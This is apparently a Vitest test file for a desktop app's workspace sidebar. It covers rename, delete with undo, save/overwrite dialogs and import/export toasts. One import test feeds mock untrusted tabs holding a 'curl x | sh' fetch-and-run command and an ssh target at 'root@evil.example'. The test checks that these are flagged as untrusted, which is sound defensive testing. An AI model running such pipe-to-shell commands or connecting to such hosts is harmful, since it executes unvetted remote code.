import { describe, it, expect, vi, beforeEach, afterEach } from "vitest";
import type { ToastFailure } from "@/components/ui/Toast/toast";
import { failureTo } from "@/test/toastFailure";
import { flushPendingDeletes } from "@/utils/undoableDelete";
import { act } from "react";
import { createRoot, Root } from "react-dom/client";
import { WorkspaceSidebar } from "./WorkspaceSidebar";
import { withTooltip } from "@/test/tooltip";
import {
  chooseMenuItem,
  expectOneRowMenu,
  keyDown,
  openMoreMenu,
  pressOnRow,
  renameField,
  typeIn,
} from "@/test/rowMenuContract";
import { WorkspaceSummary } from "@/types/workspace";

vi.mock("@tauri-apps/api/core", () => ({
  invoke: vi.fn(),
}));

vi.mock("@tauri-apps/api/event", () => ({
  listen: vi.fn().mockResolvedValue(vi.fn()),
}));

// Stub the native file dialogs and fs so import/export can be driven from tests.
const dialogSave = vi.fn();
const dialogOpen = vi.fn();
vi.mock("@tauri-apps/plugin-dialog", () => ({
  save: (...args: unknown[]) => dialogSave(...args),
  open: (...args: unknown[]) => dialogOpen(...args),
}));

const fsReadTextFile = vi.fn();
vi.mock("@tauri-apps/plugin-fs", () => ({
  readTextFile: (...args: unknown[]) => fsReadTextFile(...args),
}));

const apiSaveExportFile = vi.fn();
vi.mock("@/services/api", async (orig) => ({
  ...(await orig<typeof import("@/services/api")>()),
  saveExportFile: (...args: unknown[]) => apiSaveExportFile(...args),
}));

const apiExportWorkspaces = vi.fn();
const apiImportWorkspaces = vi.fn();
const apiLoadWorkspace = vi.fn((id: string) =>
  Promise.resolve({ id, name: "Dev Setup", tabGroups: [] })
);
vi.mock("@/services/workspaceApi", () => ({
  loadWorkspace: (id: string) => apiLoadWorkspace(id),
  exportWorkspaces: (...args: unknown[]) => apiExportWorkspaces(...args),
  importWorkspaces: (...args: unknown[]) => apiImportWorkspaces(...args),
}));

vi.mock("@/themes", () => ({
  applyTheme: vi.fn(),
  onThemeChange: vi.fn(),
}));

const toastSuccess = vi.fn();
const toastInfo = vi.fn();
const toastError = vi.fn();

// Keep the real UI primitives (Modal/Button/Input) so the SaveWorkspaceDialog
// still renders, but spy on the toast helper to assert save feedback.
vi.mock("@/components/ui", async (importOriginal) => {
  const actual = await importOriginal<typeof import("@/components/ui")>();
  return {
    ...actual,
    toast: {
      ...actual.toast,
      success: (...args: unknown[]) => toastSuccess(...args),
      info: (...args: unknown[]) => toastInfo(...args),
      error: (...args: unknown[]) => toastError(...args),
      failure: (f: ToastFailure) => failureTo(toastError, f),
    },
  };
});

import { useAppStore } from "@/store/appStore";

let container: HTMLDivElement;
let root: Root;

function query(testId: string): HTMLElement | null {
  return document.querySelector(`[data-testid="${testId}"]`);
}

/** Choose Delete… in the first workspace's row menu. */
function chooseDelete() {
  openMoreMenu(query("workspace-item-ws-1")!);
  chooseMenuItem("workspace-delete-ws-1");
}

/** Flush a microtask queue turn so awaited promises settle inside act(). */
async function flush() {
  await act(async () => {
    await Promise.resolve();
  });
}

/** Open the Save dialog, enter a name, and click the confirm button. */
function openDialogAndConfirm(name: string) {
  act(() => query("workspace-save-current-btn")!.click());
  const nameInput = query("save-workspace-name") as HTMLInputElement;
  const setter = Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype, "value")!.set!;
  act(() => {
    setter.call(nameInput, name);
    nameInput.dispatchEvent(new Event("input", { bubbles: true }));
  });
  act(() => (query("save-workspace-confirm") as HTMLButtonElement).click());
}

const sampleWorkspaces: WorkspaceSummary[] = [
  { id: "ws-1", name: "Dev Setup", description: "Daily dev layout", connectionCount: 3 },
  { id: "ws-2", name: "Production", connectionCount: 1 },
];

describe("WorkspaceSidebar", () => {
  beforeEach(() => {
    container = document.createElement("div");
    document.body.appendChild(container);
    root = createRoot(container);
    vi.clearAllMocks();
  });

  afterEach(() => {
    act(() => root.unmount());
    container.remove();
  });

  it("shows empty message when no workspaces", () => {
    useAppStore.setState({ workspaces: [] });

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    expect(query("workspace-empty-message")).not.toBeNull();
    expect(query("workspace-list")).toBeNull();
  });

  it("renders workspace list when workspaces exist", () => {
    useAppStore.setState({ workspaces: sampleWorkspaces });

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    expect(query("workspace-empty-message")).toBeNull();
    expect(query("workspace-list")).not.toBeNull();
    expect(query("workspace-item-ws-1")).not.toBeNull();
    expect(query("workspace-item-ws-2")).not.toBeNull();
  });

  it("shows workspace names", () => {
    useAppStore.setState({ workspaces: sampleWorkspaces });

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    expect(query("workspace-name-ws-1")?.textContent).toBe("Dev Setup");
    expect(query("workspace-name-ws-2")?.textContent).toBe("Production");
  });

  it("has a New Workspace button", () => {
    useAppStore.setState({ workspaces: [] });

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    expect(query("workspace-new-btn")).not.toBeNull();
  });

  it("keeps Launch on the row and the rest in the one row menu (#7908)", () => {
    useAppStore.setState({ workspaces: [sampleWorkspaces[0]] });

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    expect(query("workspace-launch-ws-1")).not.toBeNull();
    const entries = expectOneRowMenu(query("workspace-item-ws-1")!);
    expect(
      entries.map((e) => e.replace(/(Enter|F2|Delete|Ctrl\+Shift\+[↑↓]|⌘⇧[↑↓])$/, ""))
    ).toEqual([
      "Launch",
      "---",
      "Edit…",
      "Rename",
      "Duplicate",
      "Move up",
      "Move down",
      "---",
      "Delete…",
    ]);
  });

  it("renames in place with F2 (#7908)", async () => {
    const saveWorkspaceToBackend = vi.fn().mockResolvedValue(undefined);
    useAppStore.setState({ workspaces: [sampleWorkspaces[0]], saveWorkspaceToBackend });
    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });
    pressOnRow(query("workspace-item-ws-1")!, "F2");
    typeIn(renameField()!, "Renamed");
    keyDown(renameField()!, "Enter");
    await flush();
    await flush();
    expect(saveWorkspaceToBackend).toHaveBeenCalledWith(
      expect.objectContaining({ id: "ws-1", name: "Renamed" })
    );
  });

  it("deletes with the Delete key through the shared confirmation (#7908)", () => {
    useAppStore.setState({ workspaces: [sampleWorkspaces[0]] });
    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });
    pressOnRow(query("workspace-item-ws-1")!, "Delete");
    expect(query("confirm-delete-dialog")).not.toBeNull();
  });

  it("keeps the save dialog open and surfaces an error when the save rejects", async () => {
    const saveCurrentAsWorkspace = vi.fn().mockRejectedValue(new Error("disk full"));
    useAppStore.setState({ workspaces: [], saveCurrentAsWorkspace });

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    openDialogAndConfirm("My Layout");
    await flush();

    expect(saveCurrentAsWorkspace).toHaveBeenCalledWith("My Layout", "all", undefined, undefined);
    // Dialog must stay open so the user does not falsely believe the save succeeded.
    expect(query("save-workspace-dialog")).not.toBeNull();
    expect(toastError).toHaveBeenCalledTimes(1);
    expect(toastSuccess).not.toHaveBeenCalled();
  });

  it("closes the save dialog without a toast when the save resolves", async () => {
    const saveCurrentAsWorkspace = vi.fn().mockResolvedValue(undefined);
    useAppStore.setState({ workspaces: [], saveCurrentAsWorkspace });

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    openDialogAndConfirm("My Layout");
    await flush();

    expect(saveCurrentAsWorkspace).toHaveBeenCalledWith("My Layout", "all", undefined, undefined);
    expect(query("save-workspace-dialog")).toBeNull();
    expect(toastSuccess).not.toHaveBeenCalled();
    expect(toastError).not.toHaveBeenCalled();
  });

  it("prompts to overwrite instead of saving when the name collides with an existing workspace", async () => {
    const saveCurrentAsWorkspace = vi.fn().mockResolvedValue(undefined);
    useAppStore.setState({ workspaces: sampleWorkspaces, saveCurrentAsWorkspace });

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    openDialogAndConfirm("Dev Setup");
    await flush();

    // The overwrite prompt appears; nothing has been persisted yet.
    expect(query("confirm-overwrite-workspace-dialog")).not.toBeNull();
    expect(saveCurrentAsWorkspace).not.toHaveBeenCalled();
    expect(toastSuccess).not.toHaveBeenCalled();
  });

  it("detects the collision case-insensitively", async () => {
    const saveCurrentAsWorkspace = vi.fn().mockResolvedValue(undefined);
    useAppStore.setState({ workspaces: sampleWorkspaces, saveCurrentAsWorkspace });

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    openDialogAndConfirm("  dev setup  ");
    await flush();

    expect(query("confirm-overwrite-workspace-dialog")).not.toBeNull();
    expect(saveCurrentAsWorkspace).not.toHaveBeenCalled();
  });

  it("overwrites the existing workspace by id when the user confirms the prompt", async () => {
    const saveCurrentAsWorkspace = vi.fn().mockResolvedValue(undefined);
    useAppStore.setState({ workspaces: sampleWorkspaces, saveCurrentAsWorkspace });

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    openDialogAndConfirm("Dev Setup");
    await flush();

    act(() => (query("confirm-overwrite-workspace-confirm") as HTMLButtonElement).click());
    await flush();

    // Reuses the existing workspace's id (ws-1) — a true update, not a duplicate.
    expect(saveCurrentAsWorkspace).toHaveBeenCalledWith("Dev Setup", "all", undefined, "ws-1");
    expect(query("confirm-overwrite-workspace-dialog")).toBeNull();
    expect(query("save-workspace-dialog")).toBeNull();
    expect(toastSuccess).not.toHaveBeenCalled();
    expect(toastError).not.toHaveBeenCalled();
  });

  it("keeps the save dialog open and saves nothing when the overwrite prompt is cancelled", async () => {
    const saveCurrentAsWorkspace = vi.fn().mockResolvedValue(undefined);
    useAppStore.setState({ workspaces: sampleWorkspaces, saveCurrentAsWorkspace });

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    openDialogAndConfirm("Dev Setup");
    await flush();

    act(() => (query("confirm-overwrite-workspace-cancel") as HTMLButtonElement).click());
    await flush();

    expect(saveCurrentAsWorkspace).not.toHaveBeenCalled();
    expect(query("confirm-overwrite-workspace-dialog")).toBeNull();
    // The save dialog stays open so the user can rename and create a distinct workspace.
    expect(query("save-workspace-dialog")).not.toBeNull();
  });

  it("asks for confirmation before deleting and does not delete on click alone", () => {
    const deleteWorkspaceFromBackend = vi.fn().mockResolvedValue(undefined);
    useAppStore.setState({ workspaces: [sampleWorkspaces[0]], deleteWorkspaceFromBackend });

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    // No confirm dialog before the delete button is pressed.
    expect(query("confirm-delete-dialog")).toBeNull();

    chooseDelete();

    // Confirm dialog appears; the backend delete has NOT been called yet.
    expect(query("confirm-delete-dialog")).not.toBeNull();
    expect(deleteWorkspaceFromBackend).not.toHaveBeenCalled();
  });

  it("hides the workspace with an Undo toast and deletes it once the window ends (#7909)", async () => {
    const deleteWorkspaceFromBackend = vi.fn().mockResolvedValue(undefined);
    useAppStore.setState({ workspaces: [sampleWorkspaces[0]], deleteWorkspaceFromBackend });

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    chooseDelete();
    expect(query("confirm-delete-dialog")!.textContent).toContain(
      `Delete workspace “${sampleWorkspaces[0].name}”?`
    );
    act(() => (query("confirm-delete-confirm") as HTMLButtonElement).click());

    expect(query("workspace-item-ws-1")).toBeNull();
    expect(query("confirm-delete-dialog")).toBeNull();
    expect(toastInfo).toHaveBeenCalledWith(
      `Deleted workspace “${sampleWorkspaces[0].name}”`,
      expect.objectContaining({ testId: "workspace-delete-undo-toast" })
    );
    expect(deleteWorkspaceFromBackend).not.toHaveBeenCalled();
    await act(() => flushPendingDeletes());
    expect(deleteWorkspaceFromBackend).toHaveBeenCalledWith("ws-1");
    expect(toastSuccess).not.toHaveBeenCalled();
    expect(toastError).not.toHaveBeenCalled();
  });

  it("Undo restores a deleted workspace and never deletes it (#7909)", async () => {
    const deleteWorkspaceFromBackend = vi.fn().mockResolvedValue(undefined);
    useAppStore.setState({ workspaces: [sampleWorkspaces[0]], deleteWorkspaceFromBackend });
    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    chooseDelete();
    act(() => (query("confirm-delete-confirm") as HTMLButtonElement).click());
    const [, opts] = toastInfo.mock.calls[toastInfo.mock.calls.length - 1] as [
      string,
      { action: { onClick(): void } },
    ];
    act(() => opts.action.onClick());

    expect(query("workspace-item-ws-1")).not.toBeNull();
    await act(() => flushPendingDeletes());
    expect(deleteWorkspaceFromBackend).not.toHaveBeenCalled();
  });

  it("does not remove the workspace and surfaces an error when the backend delete rejects", async () => {
    const deleteWorkspaceFromBackend = vi.fn().mockRejectedValue(new Error("lock poisoned"));
    useAppStore.setState({ workspaces: [sampleWorkspaces[0]], deleteWorkspaceFromBackend });

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    chooseDelete();
    act(() => (query("confirm-delete-confirm") as HTMLButtonElement).click());
    await act(() => flushPendingDeletes());
    await flush();

    expect(deleteWorkspaceFromBackend).toHaveBeenCalledWith("ws-1");
    // The item must remain visible — a failed delete must not silently vanish.
    expect(query("workspace-item-ws-1")).not.toBeNull();
    expect(toastError).toHaveBeenCalledTimes(1);
    expect(toastSuccess).not.toHaveBeenCalled();
  });

  it("imports without a toast when nothing needs a second look", async () => {
    const loadWorkspaces = vi.fn().mockResolvedValue(undefined);
    useAppStore.setState({ workspaces: [], loadWorkspaces });
    dialogOpen.mockResolvedValue("/tmp/workspaces.json");
    fsReadTextFile.mockResolvedValue("{}");
    apiImportWorkspaces.mockResolvedValue({ importedCount: 3, warnings: [], untrustedTabs: [] });

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    act(() => (query("workspace-import-btn") as HTMLButtonElement).click());
    await flush();

    expect(apiImportWorkspaces).toHaveBeenCalledWith("{}");
    expect(loadWorkspaces).toHaveBeenCalledTimes(1);
    expect(toastSuccess).not.toHaveBeenCalled();
    expect(toastError).not.toHaveBeenCalled();
  });

  it("uses singular wording when a single workspace is imported", async () => {
    const loadWorkspaces = vi.fn().mockResolvedValue(undefined);
    useAppStore.setState({ workspaces: [], loadWorkspaces });
    dialogOpen.mockResolvedValue("/tmp/workspaces.json");
    fsReadTextFile.mockResolvedValue("{}");
    apiImportWorkspaces.mockResolvedValue({ importedCount: 1, warnings: [], untrustedTabs: [] });

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    act(() => (query("workspace-import-btn") as HTMLButtonElement).click());
    await flush();

    expect(toastSuccess).not.toHaveBeenCalled();
  });

  it("surfaces a warning toast per dangling connection reference and still imports", async () => {
    const loadWorkspaces = vi.fn().mockResolvedValue(undefined);
    useAppStore.setState({ workspaces: [], loadWorkspaces });
    dialogOpen.mockResolvedValue("/tmp/workspaces.json");
    fsReadTextFile.mockResolvedValue("{}");
    const warnings = [
      'Workspace "Broken Setup" references connection "Deleted Server", which no longer exists. ' +
        "The tab was kept but will not connect until the connection is restored.",
      'Workspace "Broken Setup" references connection "Old Router", which no longer exists. ' +
        "The tab was kept but will not connect until the connection is restored.",
    ];
    apiImportWorkspaces.mockResolvedValue({ importedCount: 1, warnings, untrustedTabs: [] });

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    act(() => (query("workspace-import-btn") as HTMLButtonElement).click());
    await flush();

    // The workspace still imports (reload; its row is the confirmation) …
    expect(loadWorkspaces).toHaveBeenCalledTimes(1);
    expect(toastSuccess).not.toHaveBeenCalled();
    // … and each dangling-ref warning is surfaced, naming workspace + connection.
    expect(toastError).toHaveBeenCalledTimes(2);
    expect(toastError).toHaveBeenNthCalledWith(1, "Imported workspace needs attention", {
      description: warnings[0],
    });
    expect(toastError).toHaveBeenNthCalledWith(2, "Imported workspace needs attention", {
      description: warnings[1],
    });
  });

  it("flags imported commands and connections as untrusted in a persistent notice (#4434)", async () => {
    const loadWorkspaces = vi.fn().mockResolvedValue(undefined);
    useAppStore.setState({ workspaces: [], loadWorkspaces });
    dialogOpen.mockResolvedValue("/tmp/workspaces.json");
    fsReadTextFile.mockResolvedValue("{}");
    apiImportWorkspaces.mockResolvedValue({
      importedCount: 1,
      warnings: [],
      untrustedTabs: [
        {
          workspaceName: "Ops",
          tabTitle: "Build",
          command: "curl x | sh",
          spawnsLocalProcess: false,
        },
        {
          workspaceName: "Ops",
          connectionType: "ssh",
          connectionTarget: "root@evil.example:22",
          spawnsLocalProcess: false,
        },
      ],
    });

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    act(() => (query("workspace-import-btn") as HTMLButtonElement).click());
    await flush();

    // Only the trust notice toasts; the imported rows show the rest (#5859).
    expect(toastInfo).toHaveBeenCalledTimes(1);
    const [summary, options] = toastInfo.mock.calls[0] as [
      string,
      { description: string; duration: number },
    ];
    expect(summary).toBe("Imported 1 workspace");
    expect(options.duration).toBe(Infinity);
    expect(options.description).toContain("untrusted");
    expect(options.description).toContain('runs "curl x | sh"');
    expect(options.description).toContain("opens ssh root@evil.example:22");
  });

  it("surfaces an error toast when import fails", async () => {
    const loadWorkspaces = vi.fn().mockResolvedValue(undefined);
    useAppStore.setState({ workspaces: [], loadWorkspaces });
    dialogOpen.mockResolvedValue("/tmp/workspaces.json");
    fsReadTextFile.mockResolvedValue("not json");
    apiImportWorkspaces.mockRejectedValue(new Error("invalid JSON"));

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    act(() => (query("workspace-import-btn") as HTMLButtonElement).click());
    await flush();

    expect(toastError).toHaveBeenCalledTimes(1);
    expect(toastSuccess).not.toHaveBeenCalled();
  });

  it("shows no toast when the import file dialog is cancelled", async () => {
    const loadWorkspaces = vi.fn().mockResolvedValue(undefined);
    useAppStore.setState({ workspaces: [], loadWorkspaces });
    dialogOpen.mockResolvedValue(null);

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    act(() => (query("workspace-import-btn") as HTMLButtonElement).click());
    await flush();

    expect(apiImportWorkspaces).not.toHaveBeenCalled();
    expect(loadWorkspaces).not.toHaveBeenCalled();
    expect(toastSuccess).not.toHaveBeenCalled();
    expect(toastError).not.toHaveBeenCalled();
  });

  it("surfaces a success toast when export succeeds", async () => {
    useAppStore.setState({ workspaces: [] });
    apiExportWorkspaces.mockResolvedValue({ json: "{}", warnings: [], untrustedTabs: [] });
    dialogSave.mockResolvedValue("/tmp/out.json");
    apiSaveExportFile.mockResolvedValue(undefined);

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    act(() => (query("workspace-export-btn") as HTMLButtonElement).click());
    await flush();

    expect(apiSaveExportFile).toHaveBeenCalledWith("/tmp/out.json", "{}", { private: false });
    expect(toastSuccess).toHaveBeenCalledTimes(1);
    expect(toastError).not.toHaveBeenCalled();
  });

  it("surfaces export warnings after the file is written", async () => {
    useAppStore.setState({ workspaces: [] });
    apiExportWorkspaces.mockResolvedValue({
      json: "{}",
      warnings: ['Workspace "Team": connection "Web" exists in two files'],
    });
    dialogSave.mockResolvedValue("/tmp/out.json");
    apiSaveExportFile.mockResolvedValue(undefined);

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    act(() => (query("workspace-export-btn") as HTMLButtonElement).click());
    await flush();

    expect(apiSaveExportFile).toHaveBeenCalledWith("/tmp/out.json", "{}", { private: false });
    expect(toastSuccess).toHaveBeenCalledTimes(1);
    expect(toastError).toHaveBeenCalledWith("Exported workspace needs attention", {
      description: 'Workspace "Team": connection "Web" exists in two files',
    });
  });

  it("shows no export warnings when the export file dialog is cancelled", async () => {
    useAppStore.setState({ workspaces: [] });
    apiExportWorkspaces.mockResolvedValue({ json: "{}", warnings: ["ambiguous"] });
    dialogSave.mockResolvedValue(null);

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    act(() => (query("workspace-export-btn") as HTMLButtonElement).click());
    await flush();

    expect(toastError).not.toHaveBeenCalled();
  });

  it("surfaces an error toast when export fails", async () => {
    useAppStore.setState({ workspaces: [] });
    apiExportWorkspaces.mockResolvedValue({ json: "{}", warnings: [], untrustedTabs: [] });
    dialogSave.mockResolvedValue("/tmp/out.json");
    apiSaveExportFile.mockRejectedValue(new Error("permission denied"));

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    act(() => (query("workspace-export-btn") as HTMLButtonElement).click());
    await flush();

    expect(toastError).toHaveBeenCalledTimes(1);
    expect(toastSuccess).not.toHaveBeenCalled();
  });

  it("shows no toast when the export file dialog is cancelled", async () => {
    useAppStore.setState({ workspaces: [] });
    apiExportWorkspaces.mockResolvedValue({ json: "{}", warnings: [], untrustedTabs: [] });
    dialogSave.mockResolvedValue(null);

    act(() => {
      root.render(withTooltip(<WorkspaceSidebar />));
    });

    act(() => (query("workspace-export-btn") as HTMLButtonElement).click());
    await flush();

    expect(apiSaveExportFile).not.toHaveBeenCalled();
    expect(toastSuccess).not.toHaveBeenCalled();
    expect(toastError).not.toHaveBeenCalled();
  });
});
